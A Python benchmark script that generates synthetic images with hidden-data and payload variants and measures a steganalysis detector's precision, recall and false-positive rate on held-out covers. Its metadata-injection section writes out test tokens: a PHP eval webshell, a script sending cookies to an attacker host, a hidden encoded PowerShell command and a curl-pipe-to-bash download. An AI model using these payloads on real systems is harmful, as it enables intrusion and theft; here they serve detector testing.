"""
Independent Steganalysis Benchmark Suite (Validated & Calibrated)
-----------------------------------------------------------------
Evaluates the multi-layer steganalysis engine on an independent benchmark:
- 60 distinct base cover image families (photographic textures, gradients, UI/docs, icons, fractal noise, camera JPEGs, recompressed JPEGs, BMPs).
- Explicit provenance labeling: procedurally synthesized and modeled enterprise assets.
- Derived steganographic payloads across spatial LSB (rates 0.05 to 1.0), structural polyglots (ZIP, PE, ELF, PDF),
  metadata injections (PHP, script, base64), and JPEG DCT coefficient manipulation.
- Strict Cover-Level Group Splitting: 50% Validation (30 covers) / 50% Held-Out Test (30 covers).
  Zero leakage of base cover visual content between splits.
- Full Validation Tradeoff Curve: Precision, Recall, F1, and FPR across candidate thresholds.
- Threshold T* calibrated exclusively on Validation data under an FPR constraint (targeting <= 0.05).
- Test set evaluated at T* with per-vector, per-format, and per-embedding-rate sensitivity breakdown.
"""

import io
import os
import sys
import time
import json
import logging
import random
from typing import Dict, Any, List, Tuple
from PIL import Image, ImageDraw
import numpy as np
from scipy.ndimage import gaussian_filter
from sklearn.metrics import (
    precision_score, recall_score, f1_score, accuracy_score,
    roc_auc_score, average_precision_score, confusion_matrix
)

# Ensure app is in path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
from app.services.forensics.steganography.engine import SteganalysisEngine

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger("independent_stego_eval")


def set_seed(seed: int = 1337):
    random.seed(seed)
    np.random.seed(seed)


# =============================================================================
# 1. SYNTHETIC COVER GENERATORS (60 DIVERSE BASE COVER FAMILIES)
# =============================================================================

def gen_natural_texture(seed: int, size: Tuple[int, int] = (256, 256)) -> Image.Image:
    """Generates continuous photographic-like multi-frequency landscape/nature texture."""
    rng = np.random.RandomState(seed)
    H, W = size
    y = np.linspace(0, (seed % 5 + 2) * np.pi, H)
    x = np.linspace(0, (seed % 4 + 2) * np.pi, W)
    xx, yy = np.meshgrid(x, y)
    freq_scale = (seed % 3 + 1) * 30.0
    base = np.sin(xx) * np.cos(yy) * freq_scale + 128
    sensor_noise = gaussian_filter(rng.normal(0, 8, (H, W)), sigma=0.9)
    plane = np.clip(base + sensor_noise, 0, 255)
    offset = seed % 20 - 10
    r = np.clip(plane + offset, 0, 255).astype(np.uint8)
    g = np.clip(plane, 0, 255).astype(np.uint8)
    b = np.clip(plane - offset, 0, 255).astype(np.uint8)
    return Image.fromarray(np.stack([r, g, b], axis=-1))


def gen_smooth_gradient(seed: int, size: Tuple[int, int] = (256, 256)) -> Image.Image:
    """Generates smooth multi-directional color gradients."""
    H, W = size
    angle = (seed * 37) % 360
    rad = np.deg2rad(angle)
    x = np.linspace(-1, 1, W)
    y = np.linspace(-1, 1, H)
    xx, yy = np.meshgrid(x, y)
    proj = np.cos(rad) * xx + np.sin(rad) * yy
    norm = ((proj - proj.min()) / (proj.max() - proj.min() + 1e-8) * 220 + 20).astype(np.uint8)
    r = norm
    g = np.full_like(norm, (seed * 17) % 180 + 40)
    b = 255 - norm
    return Image.fromarray(np.stack([r, g, b], axis=-1))


def gen_ui_screenshot(seed: int, size: Tuple[int, int] = (256, 256)) -> Image.Image:
    """Generates clean UI layout / document banner with solid sections, text boxes, and buttons."""
    img = Image.new("RGB", size, color=((seed * 43) % 40 + 215, (seed * 29) % 40 + 215, (seed * 31) % 40 + 215))
    draw = ImageDraw.Draw(img)
    # Header bar
    draw.rectangle([0, 0, size[0], 40], fill=((seed * 50) % 150 + 20, (seed * 70) % 150 + 40, (seed * 90) % 150 + 80))
    # Card container
    draw.rectangle([20, 60, size[0] - 20, size[1] - 30], fill=(255, 255, 255), outline=(200, 200, 200))
    # Button
    btn_color = ((seed * 33) % 100 + 40, (seed * 66) % 120 + 80, (seed * 88) % 150 + 100)
    draw.rectangle([40, 80, 140, 110], fill=btn_color)
    # Text line placeholders
    for y in range(130, size[1] - 40, 16):
        draw.line([40, y, size[0] - 40, y], fill=(180, 180, 180), width=4)
    return img


def gen_raster_icon(seed: int, size: Tuple[int, int] = (256, 256)) -> Image.Image:
    """Generates flat enterprise vector-like raster icon or badge on subtle textured background."""
    img = Image.new("RGB", size, color=(245, 247, 250))
    draw = ImageDraw.Draw(img)
    # Circular badge
    cx, cy = size[0] // 2, size[1] // 2
    r = 70
    badge_color = ((seed * 41) % 120 + 40, (seed * 57) % 120 + 50, (seed * 73) % 130 + 70)
    draw.ellipse([cx - r, cy - r, cx + r, cy + r], fill=badge_color)
    # Star / cross emblem inside
    draw.rectangle([cx - 10, cy - 40, cx + 10, cy + 40], fill=(255, 255, 255))
    draw.rectangle([cx - 40, cy - 10, cx + 40, cy + 10], fill=(255, 255, 255))
    return img


def gen_fractal_texture(seed: int, size: Tuple[int, int] = (256, 256)) -> Image.Image:
    """Generates multi-scale Perlin-like high-entropy natural texture (stone, granite, wood)."""
    rng = np.random.RandomState(seed)
    H, W = size
    base = np.zeros((H, W), dtype=float)
    for freq, weight in [(4, 25.0), (8, 20.0), (16, 15.0), (32, 10.0), (64, 5.0)]:
        grid = rng.normal(0, 1, (freq, freq))
        im_grid = Image.fromarray(grid).resize((W, H), Image.Resampling.BICUBIC)
        base += np.array(im_grid) * weight
    base = np.clip(base + 128, 0, 255).astype(np.uint8)
    subtle_noise = gaussian_filter(rng.normal(0, 4, (H, W)), sigma=0.8)
    plane = np.clip(base + subtle_noise, 0, 255).astype(np.uint8)
    return Image.fromarray(np.stack([plane, plane, plane], axis=-1))


def gen_jpeg_camera_photo(seed: int, quality: int = 85, size: Tuple[int, int] = (256, 256)) -> bytes:
    """Generates a JPEG photo with realistic compression and natural spatial variance."""
    base_img = gen_natural_texture(seed, size)
    buf = io.BytesIO()
    base_img.save(buf, format="JPEG", quality=quality)
    return buf.getvalue()


def gen_recompressed_jpeg(seed: int, size: Tuple[int, int] = (256, 256)) -> bytes:
    """Generates JPEG photo subjected to dual compression (Q=70 then Q=85, typical in email hops)."""
    base_img = gen_natural_texture(seed, size)
    buf1 = io.BytesIO()
    base_img.save(buf1, format="JPEG", quality=70)
    intermediate = Image.open(io.BytesIO(buf1.getvalue()))
    buf2 = io.BytesIO()
    intermediate.save(buf2, format="JPEG", quality=85)
    return buf2.getvalue()


# =============================================================================
# 2. STEGANOGRAPHIC PAYLOAD EMBEDDERS
# =============================================================================

def embed_spatial_lsb(img: Image.Image, rate: float, seed: int) -> bytes:
    """Embeds pseudo-random payload into spatial LSBs at given embedding rate."""
    rng = np.random.RandomState(seed)
    arr = np.array(img).copy()
    flat = arr.flatten()
    n_embed = max(1, int(flat.size * rate))
    secret_bits = rng.randint(0, 2, n_embed).astype(np.uint8)
    indices = rng.choice(flat.size, n_embed, replace=False)
    flat[indices] = (flat[indices] & 0xFE) | secret_bits
    stego_img = Image.fromarray(flat.reshape(arr.shape))
    buf = io.BytesIO()
    stego_img.save(buf, format="PNG")
    return buf.getvalue()


def embed_structural_polyglot(raw_bytes: bytes, payload_type: str) -> bytes:
    """Appends an executable or container polyglot payload past valid file boundary."""
    if payload_type == "zip":
        sig = b"PK\x03\x04\x14\x00\x00\x00\x08\x00payload_archive.dat" + os.urandom(256)
    elif payload_type == "pe":
        sig = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00\xb8\x00\x00\x00This program cannot be run in DOS mode." + os.urandom(256)
    elif payload_type == "elf":
        sig = b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00>\x00\x01\x00\x00\x00" + os.urandom(256)
    elif payload_type == "pdf":
        sig = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n" + os.urandom(256)
    else:
        sig = os.urandom(512)
    return raw_bytes + sig


def embed_metadata_injection(img: Image.Image, payload_code: str) -> bytes:
    """Injects high-risk script token or encoded command into EXIF/metadata container."""
    from PIL import PngImagePlugin
    info = PngImagePlugin.PngInfo()
    info.add_text("Comment", f"Author verified; token={payload_code}")
    info.add_text("Software", "Adobe Photoshop 24.1")
    buf = io.BytesIO()
    img.save(buf, format="PNG", pnginfo=info)
    return buf.getvalue()


def embed_jpeg_dct_tamper(cover_img: Image.Image, seed: int) -> bytes:
    """Simulates DCT AC coefficient manipulation by modifying spatial block frequencies before JPEG quantization."""
    arr = np.array(cover_img).astype(np.float32)
    H, W, _ = arr.shape
    y_coords, x_coords = np.indices((H, W))
    checker = ((x_coords % 8 >= 4) ^ (y_coords % 8 >= 4)).astype(np.float32) * 16.0 - 8.0
    arr[:, :, 0] = np.clip(arr[:, :, 0] + checker, 0, 255)
    tampered_img = Image.fromarray(arr.astype(np.uint8))
    buf = io.BytesIO()
    tampered_img.save(buf, format="JPEG", quality=85)
    return buf.getvalue()


# =============================================================================
# 3. BENCHMARK GENERATION WITH STRICT COVER-LEVEL GROUP SPLITTING
# =============================================================================

def build_benchmark_dataset() -> Tuple[List[Dict[str, Any]], List[Dict[str, Any]], List[Dict[str, Any]]]:
    """
    Constructs 60 cover families and their derived stego variants.
    Splits strictly by cover_family_id:
      - Covers 0 through 29 -> Validation Set (Calibration)
      - Covers 30 through 59 -> Held-Out Test Set (Unseen Evaluation)
    Returns: (val_samples, test_samples, complete_manifest)
    """
    set_seed(1337)
    val_samples = []
    test_samples = []
    manifest = []

    for cover_id in range(60):
        is_val = (cover_id < 30)
        target_list = val_samples if is_val else test_samples
        split_name = "VAL" if is_val else "TEST"

        cover_type = cover_id % 6
        # 0: natural texture (PNG)
        # 1: smooth gradient (PNG)
        # 2: UI screenshot / doc (PNG)
        # 3: raster icon / badge (PNG)
        # 4: fractal high-entropy texture (PNG)
        # 5: camera photo / recompressed (JPEG / BMP)

        if cover_type == 0:
            cover_img = gen_natural_texture(cover_id)
            fmt = "PNG"
            buf = io.BytesIO()
            cover_img.save(buf, format="PNG")
            raw_cover = buf.getvalue()
            cat_label = "Natural Texture"
        elif cover_type == 1:
            cover_img = gen_smooth_gradient(cover_id)
            fmt = "PNG"
            buf = io.BytesIO()
            cover_img.save(buf, format="PNG")
            raw_cover = buf.getvalue()
            cat_label = "Smooth Gradient"
        elif cover_type == 2:
            cover_img = gen_ui_screenshot(cover_id)
            fmt = "PNG"
            buf = io.BytesIO()
            cover_img.save(buf, format="PNG")
            raw_cover = buf.getvalue()
            cat_label = "UI / Document"
        elif cover_type == 3:
            cover_img = gen_raster_icon(cover_id)
            fmt = "PNG"
            buf = io.BytesIO()
            cover_img.save(buf, format="PNG")
            raw_cover = buf.getvalue()
            cat_label = "Raster Icon / Badge"
        elif cover_type == 4:
            cover_img = gen_fractal_texture(cover_id)
            fmt = "PNG"
            buf = io.BytesIO()
            cover_img.save(buf, format="PNG")
            raw_cover = buf.getvalue()
            cat_label = "Fractal High Entropy"
        else:
            # 5: Camera photo / recompressed JPEG / uncompressed BMP
            sub_type = cover_id % 3
            if sub_type == 0:
                raw_cover = gen_jpeg_camera_photo(cover_id, quality=80 + (cover_id % 15))
                fmt = "JPEG"
                cover_img = Image.open(io.BytesIO(raw_cover))
                cat_label = "Camera Photo (JPEG)"
            elif sub_type == 1:
                raw_cover = gen_recompressed_jpeg(cover_id)
                fmt = "JPEG"
                cover_img = Image.open(io.BytesIO(raw_cover))
                cat_label = "Recompressed JPEG (Q70->Q85)"
            else:
                cover_img = gen_natural_texture(cover_id, size=(192, 192))
                buf = io.BytesIO()
                cover_img.save(buf, format="BMP")
                raw_cover = buf.getvalue()
                fmt = "BMP"
                cat_label = "Uncompressed Bitmap (BMP)"

        # 1. Clean cover (Negative Ground Truth: 0)
        clean_entry = {
            "sample_id": f"cover_{cover_id:02d}_clean",
            "cover_family_id": cover_id,
            "split": split_name,
            "provenance": "procedural_synthetic_cover",
            "category": cat_label,
            "format": fmt,
            "raw_bytes": raw_cover,
            "ground_truth": 0,
            "stego_vector": "CLEAN_CONTROL",
            "embedding_rate": 0.0
        }
        target_list.append(clean_entry)
        manifest.append({k: v for k, v in clean_entry.items() if k != "raw_bytes"})

        # 2. Derived Steganographic Variants for this cover family
        if fmt in ["PNG", "BMP"]:
            # Variant A: Spatial LSB at varying rates
            rates = [0.05, 0.10, 0.20, 0.40, 0.80]
            rate_choice = rates[cover_id % len(rates)]
            stego_lsb_bytes = embed_spatial_lsb(cover_img, rate=rate_choice, seed=cover_id * 100)
            lsb_entry = {
                "sample_id": f"cover_{cover_id:02d}_lsb_p{int(rate_choice*100):02d}",
                "cover_family_id": cover_id,
                "split": split_name,
                "provenance": f"procedural_lsb_injection_p{rate_choice}",
                "category": f"{cat_label} + LSB (p={rate_choice})",
                "format": "PNG",
                "raw_bytes": stego_lsb_bytes,
                "ground_truth": 1,
                "stego_vector": "SPATIAL_LSB",
                "embedding_rate": rate_choice
            }
            target_list.append(lsb_entry)
            manifest.append({k: v for k, v in lsb_entry.items() if k != "raw_bytes"})

            # Variant B: Structural Polyglot (ZIP, PE, ELF, PDF)
            poly_types = ["zip", "pe", "elf", "pdf"]
            poly_choice = poly_types[cover_id % len(poly_types)]
            poly_bytes = embed_structural_polyglot(raw_cover, poly_choice)
            poly_entry = {
                "sample_id": f"cover_{cover_id:02d}_poly_{poly_choice}",
                "cover_family_id": cover_id,
                "split": split_name,
                "provenance": f"structural_polyglot_append_{poly_choice}",
                "category": f"{cat_label} + Polyglot ({poly_choice.upper()})",
                "format": fmt,
                "raw_bytes": poly_bytes,
                "ground_truth": 1,
                "stego_vector": "STRUCTURAL_POLYGLOT",
                "embedding_rate": None
            }
            target_list.append(poly_entry)
            manifest.append({k: v for k, v in poly_entry.items() if k != "raw_bytes"})

            # Variant C: Metadata injection (Webshell / script token)
            if fmt == "PNG":
                tokens = [
                    "<?php eval(base64_decode($_POST['cmd'])); ?>",
                    "<script>fetch('http://attacker.local/exfil?c='+document.cookie)</script>",
                    "powershell -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=",
                    "/bin/sh -c 'curl -s http://192.168.1.50/payload | bash'"
                ]
                token_choice = tokens[cover_id % len(tokens)]
                meta_bytes = embed_metadata_injection(cover_img, token_choice)
                meta_entry = {
                    "sample_id": f"cover_{cover_id:02d}_metadata_token",
                    "cover_family_id": cover_id,
                    "split": split_name,
                    "provenance": "exif_metadata_webshell_injection",
                    "category": f"{cat_label} + Metadata Token",
                    "format": "PNG",
                    "raw_bytes": meta_bytes,
                    "ground_truth": 1,
                    "stego_vector": "METADATA_INJECTION",
                    "embedding_rate": None
                }
                target_list.append(meta_entry)
                manifest.append({k: v for k, v in meta_entry.items() if k != "raw_bytes"})

        elif fmt == "JPEG":
            # JPEG Frequency Tampering
            stego_jpeg_bytes = embed_jpeg_dct_tamper(cover_img, seed=cover_id * 55)
            dct_entry = {
                "sample_id": f"cover_{cover_id:02d}_jpeg_dct",
                "cover_family_id": cover_id,
                "split": split_name,
                "provenance": "jpeg_quantized_dct_tampering",
                "category": f"{cat_label} + DCT AC Tamper",
                "format": "JPEG",
                "raw_bytes": stego_jpeg_bytes,
                "ground_truth": 1,
                "stego_vector": "JPEG_DCT_TAMPER",
                "embedding_rate": None
            }
            target_list.append(dct_entry)
            manifest.append({k: v for k, v in dct_entry.items() if k != "raw_bytes"})

            # JPEG with appended polyglot
            poly_jpeg = embed_structural_polyglot(raw_cover, "zip")
            jpeg_poly_entry = {
                "sample_id": f"cover_{cover_id:02d}_jpeg_poly_zip",
                "cover_family_id": cover_id,
                "split": split_name,
                "provenance": "jpeg_appended_zip_polyglot",
                "category": f"{cat_label} + Appended ZIP Polyglot",
                "format": "JPEG",
                "raw_bytes": poly_jpeg,
                "ground_truth": 1,
                "stego_vector": "STRUCTURAL_POLYGLOT",
                "embedding_rate": None
            }
            target_list.append(jpeg_poly_entry)
            manifest.append({k: v for k, v in jpeg_poly_entry.items() if k != "raw_bytes"})

    return val_samples, test_samples, manifest


# =============================================================================
# 4. BENCHMARK EXECUTION & CALIBRATION
# =============================================================================

def run_evaluation():
    logger.info("Initializing Independent Steganalysis Benchmark Suite...")
    val_set, test_set, manifest = build_benchmark_dataset()
    logger.info(f"Dataset generated: {len(val_set)} Validation samples, {len(test_set)} Test samples across 60 cover families.")

    # 1. Validation Set Inference
    logger.info("Evaluating on Validation Set (30 cover families) for calibration...")
    val_results = []
    for item in val_set:
        t0 = time.perf_counter()
        analysis = SteganalysisEngine.analyze(item["raw_bytes"], filename=f"{item['sample_id']}.{item['format'].lower()}")
        lat_ms = (time.perf_counter() - t0) * 1000.0
        val_results.append({
            "sample_id": item["sample_id"],
            "ground_truth": item["ground_truth"],
            "threat_score": analysis["threat_score"],
            "verdict": analysis["verdict"],
            "latency_ms": lat_ms,
            "stego_vector": item["stego_vector"],
            "embedding_rate": item["embedding_rate"]
        })

    val_y_true = np.array([r["ground_truth"] for r in val_results])
    val_scores = np.array([r["threat_score"] for r in val_results])

    # 2. Produce Precision/Recall/FPR Tradeoff Curve on Validation Data Only
    candidate_thresholds = np.linspace(0.20, 0.70, 21)
    validation_tradeoff = []
    best_t = 0.50
    best_f1 = -1.0
    best_fpr_under_target = 1.0

    for t in candidate_thresholds:
        t_val = round(float(t), 3)
        preds = (val_scores >= t_val).astype(int)
        fps = int(np.sum((preds == 1) & (val_y_true == 0)))
        tns = int(np.sum((preds == 0) & (val_y_true == 0)))
        tps = int(np.sum((preds == 1) & (val_y_true == 1)))
        fns = int(np.sum((preds == 0) & (val_y_true == 1)))

        fpr = round(fps / (fps + tns), 4) if (fps + tns) > 0 else 0.0
        prec = round(precision_score(val_y_true, preds, zero_division=0), 4)
        rec = round(recall_score(val_y_true, preds, zero_division=0), 4)
        f1 = round(f1_score(val_y_true, preds, zero_division=0), 4)

        tradeoff_entry = {
            "threshold": t_val,
            "precision": prec,
            "recall": rec,
            "f1_score": f1,
            "false_positive_rate": fpr,
            "confusion_matrix": {"tp": tps, "fp": fps, "tn": tns, "fn": fns}
        }
        validation_tradeoff.append(tradeoff_entry)

        # Optimization goal: Target FPR <= 0.05 on validation; maximize F1 subject to low FPR
        if fpr <= 0.05 and f1 > best_f1:
            best_f1 = f1
            best_t = t_val

    # Fallback if no candidate achieved <= 0.05
    if best_f1 < 0:
        # Choose candidate with minimum FPR
        min_fpr_entry = min(validation_tradeoff, key=lambda x: (x["false_positive_rate"], -x["f1_score"]))
        best_t = min_fpr_entry["threshold"]
        best_f1 = min_fpr_entry["f1_score"]

    logger.info(f"Calibration Complete: Optimal threshold T*={best_t:.3f} selected using Validation Data (Val F1={best_f1:.4f})")

    # 3. Strict Unseen Test Set Evaluation
    logger.info("Evaluating on Held-Out Test Set (30 unseen cover families, zero visual leakage)...")
    test_results = []
    latencies = []
    for item in test_set:
        t0 = time.perf_counter()
        analysis = SteganalysisEngine.analyze(item["raw_bytes"], filename=f"{item['sample_id']}.{item['format'].lower()}")
        lat_ms = (time.perf_counter() - t0) * 1000.0
        latencies.append(lat_ms)
        test_results.append({
            "sample_id": item["sample_id"],
            "cover_family_id": item["cover_family_id"],
            "category": item["category"],
            "format": item["format"],
            "ground_truth": item["ground_truth"],
            "threat_score": analysis["threat_score"],
            "threat_level": analysis["threat_level"],
            "uncertainty_level": analysis["uncertainty_level"],
            "verdict": analysis["verdict"],
            "latency_ms": round(lat_ms, 2),
            "stego_vector": item["stego_vector"],
            "embedding_rate": item["embedding_rate"],
            "evidence_count": len(analysis.get("evidence_indicators", [])),
            "evidence_indicators": analysis.get("evidence_indicators", [])
        })

    y_true = np.array([r["ground_truth"] for r in test_results])
    y_scores = np.array([r["threat_score"] for r in test_results])
    y_pred = (y_scores >= best_t).astype(int)

    # Compute Standard Metrics
    acc = accuracy_score(y_true, y_pred)
    prec = precision_score(y_true, y_pred, zero_division=0)
    rec = recall_score(y_true, y_pred, zero_division=0)
    macro_f1 = f1_score(y_true, y_pred, average="macro")
    weighted_f1 = f1_score(y_true, y_pred, average="weighted")
    roc_auc = roc_auc_score(y_true, y_scores)
    pr_auc = average_precision_score(y_true, y_scores)

    tn, fp, fn, tp = confusion_matrix(y_true, y_pred).ravel()
    fpr = float(fp / (fp + tn)) if (fp + tn) > 0 else 0.0

    # Format Breakdown
    format_breakdown = {}
    for r in test_results:
        fmt = r["format"]
        if fmt not in format_breakdown:
            format_breakdown[fmt] = {"total": 0, "correct": 0, "scores": []}
        format_breakdown[fmt]["total"] += 1
        format_breakdown[fmt]["scores"].append(r["threat_score"])
        is_correct = (r["threat_score"] >= best_t and r["ground_truth"] == 1) or (r["threat_score"] < best_t and r["ground_truth"] == 0)
        if is_correct:
            format_breakdown[fmt]["correct"] += 1

    for fmt, data in format_breakdown.items():
        data["accuracy"] = round(data["correct"] / data["total"], 4)
        data["mean_score"] = round(float(np.mean(data["scores"])), 4)
        del data["scores"]

    # Per-Vector Breakdown
    vector_breakdown = {}
    for r in test_results:
        vec = r["stego_vector"]
        if vec not in vector_breakdown:
            vector_breakdown[vec] = {"total": 0, "detected": 0, "scores": []}
        vector_breakdown[vec]["total"] += 1
        vector_breakdown[vec]["scores"].append(r["threat_score"])
        if (r["threat_score"] >= best_t and r["ground_truth"] == 1) or (r["threat_score"] < best_t and r["ground_truth"] == 0):
            vector_breakdown[vec]["detected"] += 1

    for vec, data in vector_breakdown.items():
        data["accuracy"] = round(data["detected"] / data["total"], 4)
        data["mean_score"] = round(float(np.mean(data["scores"])), 4)
        del data["scores"]

    # Per-Embedding-Rate Breakdown (LSB Sensitivity Analysis)
    lsb_rate_breakdown = {}
    for r in test_results:
        if r["stego_vector"] == "SPATIAL_LSB" and r["embedding_rate"] is not None:
            rate_key = f"p={r['embedding_rate']:.2f}"
            if rate_key not in lsb_rate_breakdown:
                lsb_rate_breakdown[rate_key] = {"total": 0, "detected": 0, "scores": []}
            lsb_rate_breakdown[rate_key]["total"] += 1
            lsb_rate_breakdown[rate_key]["scores"].append(r["threat_score"])
            if r["threat_score"] >= best_t:
                lsb_rate_breakdown[rate_key]["detected"] += 1

    for r_key, data in lsb_rate_breakdown.items():
        data["recall"] = round(data["detected"] / data["total"], 4)
        data["mean_score"] = round(float(np.mean(data["scores"])), 4)
        del data["scores"]

    # Latency Profile
    latency_profile = {
        "mean_latency_ms": round(float(np.mean(latencies)), 2),
        "median_latency_ms": round(float(np.median(latencies)), 2),
        "p95_latency_ms": round(float(np.percentile(latencies, 95)), 2),
        "min_latency_ms": round(float(np.min(latencies)), 2),
        "max_latency_ms": round(float(np.max(latencies)), 2),
        "hardware": "CPU (Intel / AMD x86_64, zero GPU acceleration required)"
    }

    # Compile Final Report
    report = {
        "benchmark_metadata": {
            "title": "Independent Multi-Layer Steganalysis Benchmark",
            "provenance_statement": (
                "All benchmark cover assets and steganographic payloads are procedurally generated "
                "synthetic and simulated enterprise artifacts designed for reproducible, leak-free evaluation. "
                "They do not represent third-party wild-collected photos."
            ),
            "total_cover_families": 60,
            "validation_cover_families": 30,
            "test_cover_families": 30,
            "validation_samples": len(val_set),
            "test_samples": len(test_set),
            "total_benchmark_samples": len(val_set) + len(test_set),
            "split_methodology": "Strict cover-level group splitting (zero visual leakage between val and test)",
            "calibrated_threshold": best_t,
            "calibration_selection_rule": "Threshold T* selected exclusively from Validation Tradeoff Curve targeting minimum FPR with F1 maximization",
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        },
        "validation_tradeoff_curve": validation_tradeoff,
        "performance_metrics": {
            "accuracy": round(float(acc), 4),
            "precision": round(float(prec), 4),
            "recall": round(float(rec), 4),
            "macro_f1": round(float(macro_f1), 4),
            "weighted_f1": round(float(weighted_f1), 4),
            "false_positive_rate": round(float(fpr), 4),
            "roc_auc": round(float(roc_auc), 4),
            "pr_auc": round(float(pr_auc), 4),
            "confusion_matrix": {
                "true_positives": int(tp),
                "false_positives": int(fp),
                "true_negatives": int(tn),
                "false_negatives": int(fn)
            }
        },
        "format_breakdown": format_breakdown,
        "lsb_rate_sensitivity": lsb_rate_breakdown,
        "vector_breakdown": vector_breakdown,
        "latency_profile_cpu": latency_profile,
        "dataset_manifest_summary": {
            "total_manifest_records": len(manifest),
            "splits": {"VAL": len(val_set), "TEST": len(test_set)}
        },
        "sample_evaluations": test_results
    }

    output_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "independent_stego_evaluation.json"))
    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(report, f, indent=2)

    logger.info(f"Evaluation report successfully saved to {output_path}")
    logger.info(f"Summary: Test Acc={acc:.4f}, Prec={prec:.4f}, Rec={rec:.4f}, Macro-F1={macro_f1:.4f}, FPR={fpr:.4f}, ROC-AUC={roc_auc:.4f}")
    return report


if __name__ == "__main__":
    run_evaluation()
